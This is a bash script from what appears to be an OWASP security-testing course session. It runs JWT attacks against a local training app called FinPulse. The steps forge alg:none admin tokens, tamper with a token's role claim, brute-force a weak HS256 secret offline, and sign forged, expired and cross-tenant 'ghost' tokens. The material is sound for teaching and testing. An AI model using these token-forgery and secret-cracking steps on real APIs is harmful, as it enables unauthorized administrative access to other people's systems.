#!/usr/bin/env bash
# QualiAdept · Security Testing (OWASP) · Sesiunea 3 · JWT: alg none, semnătură, secret slab, exp, utilizator fantomă
# ⚖️ Rulează DOAR pe laboratorul local FinPulse. BASE implicit: http://localhost:3000
set -u
BASE="${BASE:-http://localhost:3000}"
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
[ -f "$HERE/../_lib.sh" ] && source "$HERE/../_lib.sh"
type login >/dev/null 2>&1 || login() { curl -s -X POST "$BASE/api/v1/auth/login" -H 'Content-Type: application/json' \
  -d "{\"email\":\"$1\",\"password\":\"$2\"}" | sed -n 's/.*"token":"\([^"]*\)".*/\1/p'; }
type b64url >/dev/null 2>&1 || b64url() { printf '%s' "$1" | base64 | tr -d '\n=' | tr '+/' '-_'; }
# jwt_part <jwt> <1|2> → decodes the header (1) or the payload (2) locally (never paste tokens into online decoders)
jwt_part() { local s; s=$(printf '%s' "$1" | cut -d. -f"$2" | tr '_-' '/+'); while [ $(( ${#s} % 4 )) -ne 0 ]; do s="$s="; done; printf '%s' "$s" | base64 -d; echo; }
# hs256 <data> <secret> → base64url HMAC-SHA256 signature (openssl)
hs256() { printf '%s' "$1" | openssl dgst -sha256 -hmac "$2" -binary | base64 | tr -d '=\n' | tr '+/' '-_'; }
# short → shortens JWTs in the output (eyJhbGciOi…)
short() { sed -E 's/(eyJ[A-Za-z0-9_-]{6})[A-Za-z0-9_.-]*/\1…/g'; }
step() { printf 'qa@finpulse-lab:~$ %s\n' "$1"; eval "$1"; printf '\n'; }
type lab_reset >/dev/null 2>&1 && lab_reset
cd "$HERE"

step 'EXP=$(( $(date +%s) + 600 )); H=$(b64url '\''{"alg":"none","typ":"JWT"}'\''); P=$(b64url "{\"sub\":\"1003\",\"tid\":\"t-alpha\",\"role\":\"admin\",\"iss\":\"finpulse\",\"aud\":\"finpulse-api\",\"exp\":$EXP}"); NONE="$H.$P."; echo "$H"'
step 'curl -s -w "\nHTTP %{http_code}\n" "$BASE/api/v1/admin/users" -H "Authorization: Bearer $NONE" | cut -c1-200'
step 'VERA=$(login vera@alpha.finpulse.test '\''Viewer#2026'\''); P2=$(jwt_part "$VERA" 2 | sed '\''s/"role":"viewer"/"role":"admin"/'\''); TAMPERED="$(echo "$VERA" | cut -d. -f1).$(b64url "$P2").$(echo "$VERA" | cut -d. -f3)"; echo "$P2"'
step 'curl -s -w "\nHTTP %{http_code}\n" "$BASE/api/v1/admin/users" -H "Authorization: Bearer $TAMPERED" | cut -c1-200'
step 'for s in password 123456 finpulse changeme secret; do if [ "$(hs256 "$(echo "$VERA" | cut -d. -f1-2)" "$s")" = "$(echo "$VERA" | cut -d. -f3)" ]; then echo "HS256 secret found offline: $s"; else echo "not: $s"; fi; done'
step 'H2=$(b64url '\''{"alg":"HS256","typ":"JWT"}'\''); WEAK="$H2.$P.$(hs256 "$H2.$P" secret)"; curl -s -w "\nHTTP %{http_code}\n" "$BASE/api/v1/admin/users" -H "Authorization: Bearer $WEAK" | cut -c1-200'
step 'OLD=$(b64url "{\"sub\":\"1001\",\"tid\":\"t-alpha\",\"role\":\"analyst\",\"iss\":\"finpulse\",\"aud\":\"finpulse-api\",\"exp\":$(( $(date +%s) - 3600 ))}"); EXPIRED="$H2.$OLD.$(hs256 "$H2.$OLD" secret)"; curl -s -w "\nHTTP %{http_code}\n" "$BASE/api/v1/profile" -H "Authorization: Bearer $EXPIRED" | cut -c1-200'
step 'GHOST="$H.$(b64url '\''{"sub":"9999","tid":"t-beta","role":"admin"}'\'')."; curl -s -w "\nHTTP %{http_code}\n" "$BASE/api/v1/admin/users" -H "Authorization: Bearer $GHOST" | cut -c1-200'
